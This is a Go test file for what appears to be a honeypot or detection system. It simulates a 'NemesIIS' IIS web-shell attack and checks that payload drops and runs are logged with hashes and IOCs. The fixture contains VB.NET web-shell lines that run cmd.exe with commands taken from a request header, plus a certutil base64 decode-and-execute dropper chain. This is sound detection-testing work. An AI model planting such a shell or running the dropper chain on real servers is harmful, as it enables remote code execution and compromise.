package core

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"slices"
	"testing"
)

// A program that NemesIIS's injected code drops through cmd and starts in a later request is logged
// as it runs, with its hash, and its file IOC gets the run sighting.
func TestNemesIISPayloadRun(t *testing.T) {
	n := newNemTest(t)
	pe := nemPE(0x8664, false, "\x00https://203.0.113.11:8443/api\x00")
	sum := sha256.Sum256(pe)
	want := hex.EncodeToString(sum[:])
	spawn := []string{"Dim p As New Diagnostics.Process()", `p.StartInfo.FileName = "cmd.exe"`,
		`p.StartInfo.Arguments = HttpContext.Current.Request.Headers("X-C")`, "p.StartInfo.UseShellExecute = False",
		"p.StartInfo.RedirectStandardOutput = True", "p.Start()", "Response.Write(p.StandardOutput.ReadToEnd())"}
	n.send("GET", "nem-run", nil, false, spawn, "X-C", `/c echo `+base64.StdEncoding.EncodeToString(pe)+
		` > C:\Windows\Tasks\r.txt & certutil -decode C:\Windows\Tasks\r.txt C:\Windows\Tasks\r.exe`)
	n.send("GET", "nem-run", nil, false, spawn, "X-C", `/c C:\Windows\Tasks\r.exe`)
	adv := n.last("request", "nem-run")["adversary"]
	if !slices.ContainsFunc(n.events("payload_drop"), func(ev map[string]any) bool { return ev["sha256"] == want }) {
		t.Fatalf("no payload_drop with %s: %v", want, n.events("payload_drop"))
	}
	if !slices.ContainsFunc(n.events("payload_run"), func(ev map[string]any) bool {
		return ev["path"] == `C:\Windows\Tasks\r.exe` && ev["sha256"] == want && ev["adversary"] == adv
	}) {
		t.Errorf("no payload_run: %v", n.events("payload_run"))
	}
	if o := n.s.T.IOC.obs["file\x00"+want]; o == nil || !slices.Contains(o.Services, "run") {
		t.Errorf("file IOC: %+v", o)
	}
}
